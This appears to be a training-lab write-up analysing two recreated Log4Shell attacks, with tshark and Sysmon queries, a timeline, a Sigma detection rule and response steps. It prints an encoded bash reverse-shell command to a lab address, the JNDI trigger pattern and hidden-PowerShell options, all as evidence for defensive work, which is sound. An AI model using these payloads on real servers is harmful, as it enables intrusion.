# Log4Shell: one flaw, two attacks and the rule that catches both

**Haris Ali** · 28 December 2026 · [PDF version](Log4Shell-Linux-Windows-investigation.pdf)

A single web request made a server open a command shell for an attacker in just over a second. I traced the Log4Shell attack on a Linux server and a Windows server, found where the two differ, and studied one detection rule that covers both.

## Case at a glance

**The question:** two web servers started calling an unknown address straight after receiving a web request. What happened, and how could a security team catch it?

| Question | Finding |
| --- | --- |
| Vulnerability | Log4Shell (CVE-2021-44228) in Log4j |
| Way in | Attack text in the User-Agent header |
| Linux result | Java opened a bash shell to 192.168.2.6 |
| Windows result | Tomcat opened PowerShell to 192.168.3.5 |
| Time from request to connection | 1.2 seconds on Linux, 4.3 seconds on Windows |
| Best detection | Java or Tomcat starting a command shell |
| Dates | 11 May 2022 (Linux) and 13 May 2022 (Windows), UTC |

This was a guided training lab, not an incident at an employer. The evidence is public: attacks recreated in a test network by the Security Datasets project. I searched the network captures with tshark, the command-line version of Wireshark, and the Sysmon logs with SQL. All addresses are private lab addresses. Both servers use 192.168.2.5 because the attacks were recorded separately.

**How Log4Shell works:** Log4j is a tool that many Java programs use to write logs. Vulnerable versions did more than record text. If the text contained `${jndi:ldap://...}`, Log4j contacted that address and could run the code it was given. An attacker only had to send text that the server would log.

## Attack timeline

| Stage | Linux, 11 May 2022 (UTC) | Windows, 13 May 2022 (UTC) |
| --- | --- | --- |
| Attack text reaches port 8080 | 18:10:20 | 08:54:05 |
| Server calls the attacker on port 1389 | 18:10:21 | 08:54:06 |
| Server downloads a .class file from port 8888 | 18:10:21 | Did not happen |
| Java or Tomcat starts a shell | 18:10:21 (bash) | 08:54:08 (PowerShell) |
| Shell connects to the attacker on port 443 | 18:10:22 | 08:54:09 |

The Windows attack skips the file download. Both attacks end with the web server starting a shell.

## Investigation, step by step

Steps 1 to 4 follow the Linux attack. Step 5 compares Windows, and step 6 turns the result into a detection rule.

### Step 1: See the attack arrive

I listed the web requests in the Linux capture, with the browser name and full address of each one.

```bash
tshark -r evidence/lab06/*reference*.pcap -Y http.request \
  -T fields -e frame.time_utc -e ip.src -e ip.dst \
  -e http.user_agent -e http.request.full_uri
```

![Terminal output showing attack text in place of a browser name, then a request for xExportObject.class](images/step1-attack-request.png)

**What it showed:**

- **The attack text sat where a browser name should be.** At 18:10:20, 192.168.2.6 sent it to the server on port 8080.
- **The server then made its own request.** One second later it downloaded `xExportObject.class` from the attacker. The name `Java/1.8.0_312` shows that Java made the request, not a person with a browser.
- **The address names the version.** It contains Log4j 2.14.0, which is vulnerable.

### Step 2: Put the connections in order

A new connection starts with a SYN packet. Listing only those packets shows who called whom, and when.

```bash
tshark -r evidence/lab06/*reference*.pcap \
  -Y 'tcp.flags.syn==1 && tcp.flags.ack==0' \
  -T fields -e frame.time_utc -e ip.src -e ip.dst -e tcp.dstport
```

![Terminal output showing one inbound connection to port 8080, then three outbound connections to ports 1389, 8888 and 443](images/step2-connections.png)

**What it showed:** one connection came in, then three went out to the same attacker, all within 1.3 seconds.

| Port | Direction | Purpose |
| --- | --- | --- |
| 8080 | In | Attack request |
| 1389 | Out | LDAP lookup that Log4j was tricked into making |
| 8888 | Out | Download of the attacker's Java code |
| 443 | Out | Reverse shell |

A web server normally answers connections. One that suddenly starts its own to an unknown address needs an explanation.

### Step 3: Look inside the Linux server

Network traffic shows the calls but not what ran. Sysmon event 1 records each program that starts, so I listed those run by the `tomcat` account.

```bash
python3 lab.py sql "SELECT UtcTime, ParentImage, Image, CommandLine
  FROM log4j_linux
  WHERE EventID='1' AND User='tomcat' ORDER BY 1"
```

The first row is the key event:

![Log row showing Java starting bash at 18:10:21.998](images/step3-java-starts-bash.png)

The rows after it show the new shell at work:

![Twelve log rows showing base64, bash, shell setup programs and finally whoami at 18:10:33](images/step3-shell-activity.png)

**What it showed:**

- **Java started bash at 18:10:21.** A web application rarely has a good reason to do that.
- **Most of the next rows are noise.** `groups`, `lesspipe`, `basename` and `dirname` are normal setup when a shell opens.
- **`whoami` came 11 seconds later.** It asks which account is in use. The pause suggests a person typing, not a script.

### Step 4: Decode the hidden command

Java gave bash a command hidden in base64, a way of writing data as plain letters and numbers. Decoding it only prints the text and does not run it.

```bash
echo 'YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjIuNi80NDMgMD4mMQo=' \
  | base64 -d
```

![Decoded command that connects bash to 192.168.2.6 on port 443](images/step4-decoded-command.png)

**What it showed:** a reverse shell. The server connects bash to the attacker's computer, and the attacker types commands through that connection. The address and port match the last connection in step 2, so the network and server evidence agree.

### Step 5: Compare the Windows attack

I ran the same two checks on the Windows evidence: which programs Tomcat started, and which connections were made.

```bash
python3 lab.py sql "SELECT UtcTime, ParentImage, Image,
  substr(CommandLine,1,60) FROM log4j_windows
  WHERE EventID='1' AND ParentImage LIKE '%tomcat%'"

tshark -r evidence/lab06/*serialized*.pcapng \
  -Y 'tcp.flags.syn==1 && tcp.flags.ack==0' \
  -T fields -e frame.time_utc -e ip.src -e ip.dst -e tcp.dstport
```

The program that started the shell:

![File path of tomcat9.exe, the parent program](images/step5-tomcat-parent.png)

The command it ran at 08:54:08, cut to 60 characters by my query:

![Start of the PowerShell command with the options for a hidden window, policy bypass and encoded command](images/step5-hidden-powershell.png)

The connections:

![Terminal output showing connections on ports 8080, 1389 and 443, with no port 8888](images/step5-connections.png)

**What it showed:**

- **Tomcat started PowerShell.** This is the Windows version of Java starting bash.
- **The options hide the activity.** `-W Hidden` hides the window, `-Exec Bypass` ignores the script policy and `-Enc` passes the command in base64. The three together are very suspicious.
- **Port 8888 is missing.** This attack never downloaded a `.class` file. The attacker sent a prepared Java object in the reply on port 1389 instead.

**This is the detection gap.** An alert that only looks for `.class` downloads would catch the Linux attack and miss the Windows one.

### Step 6: Find one rule for both attacks

The network details changed, but the result did not: Java or Tomcat started a shell. The lab includes a rule for that behaviour in Sigma, a shared format for detection rules. I translated it for two security tools.

```bash
python3 lab.py siem rules/sigma/lab06_java_spawns_shell.yml
```

Splunk result, with line breaks added:

```
(ParentImage IN ("*\\java*", "*\\tomcat*", "*/java*"))
(Image IN ("*\\cmd.exe", "*\\powershell.exe", "*\\pwsh.exe",
  "*/bash", "*/sh"))
```

Microsoft Defender result, with line breaks added:

```
DeviceProcessEvents
| where (InitiatingProcessFolderPath contains "\\java"
    or InitiatingProcessFolderPath contains "\\tomcat"
    or InitiatingProcessFolderPath contains "/java")
  and (FolderPath endswith "\\cmd.exe"
    or FolderPath endswith "\\powershell.exe"
    or FolderPath endswith "\\pwsh.exe"
    or FolderPath endswith "/bash"
    or FolderPath endswith "/sh")
```

**What it showed:** the key events from steps 3 and 5 both meet the rule's conditions. It does not depend on the attacker's address, port or file names, which are easy to change. Build servers and Java programs that run scripts can also trigger it, so it needs testing on normal activity first.

## Indicators and attack techniques

| Indicator | Role in the attack | Action |
| --- | --- | --- |
| Text containing `${jndi:` in web requests | Triggers the flaw | Hunt in all web logs |
| Java or Tomcat starting a shell | Result of a successful attack | Alert |
| 192.168.2.6 | Attacker of the Linux server | Block and hunt |
| 192.168.3.5 | Attacker of the Windows server | Block and hunt |
| Outbound port 1389 from a web server | LDAP lookup in both attacks | Block and hunt |
| `xExportObject.class` from port 8888 | Attacker's Java code, Linux only | Hunt |

Attackers can disguise the `${jndi:` text, so finding none does not prove that a server is safe.

These behaviours map to MITRE ATT&CK, the standard catalogue of attacker techniques:

| Technique | ID | Evidence |
| --- | --- | --- |
| Exploit public-facing application | T1190 | Attack text sent to the web server |
| Unix shell | T1059.004 | Java started bash |
| PowerShell | T1059.001 | Tomcat started PowerShell |
| Ingress tool transfer | T1105 | Server downloaded xExportObject.class |
| Command obfuscation | T1027.010 | Commands hidden in base64 |
| Hidden window | T1564.003 | PowerShell run with -W Hidden |
| System owner/user discovery | T1033 | whoami |

## How I would respond

1. **Isolate both servers and keep them switched on.** Preserve memory and logs before anything is cleaned.
2. **Block outbound connections from web servers** unless they are needed. Both attacks relied on the server calling out.
3. **Update Log4j everywhere to a current supported version.** Version 2.15.0 was the first fix for Java 8, and later releases fixed related flaws. Updating Java alone is not enough.
4. **Search all systems** for `${jndi:` in web logs and for Java or Tomcat starting a shell.
5. **Rebuild both servers** from a clean source and change every password and key stored on them.
6. **Turn on the detection rule** after testing it on normal activity.

**Patching does not remove an attacker.** It closes the door, but anyone who came in earlier may still be inside. That is why the search and the rebuild are separate steps.

## What the evidence could not prove

- **What the attacker did next.** The Linux capture ends moments after `whoami`, and the Windows capture ends about 20 seconds after the attack.
- **What the full Windows command does.** I looked at the first 60 characters only. Decoding the rest is the next step.
- **Whether other servers were attacked.** The evidence covers these two only.
- **How noisy the rule would be.** I compared it with this attack evidence, not with a company's normal activity.

## Skills practised

- Connecting network traffic to the programs that ran on a server
- Reading Sysmon logs from Linux and Windows with SQL
- Decoding a base64 command safely
- Comparing two versions of one attack to find a detection gap
- Translating a Sigma rule for Splunk and Microsoft Defender
- Mapping evidence to MITRE ATT&CK

## Sources

- Evidence: [Log4Shell datasets](https://github.com/OTRF/Security-Datasets/tree/master/datasets/compound/Log4Shell) by the Security Datasets project, May 2022
- Vulnerability and fixed versions: [Apache Logging Services security page](https://logging.apache.org/security.html)
- Response guidance: [CISA joint advisory AA21-356A](https://us-cert.cisa.gov/ncas/alerts/aa21-356a)
- Techniques: [MITRE ATT&CK](https://attack.mitre.org/)
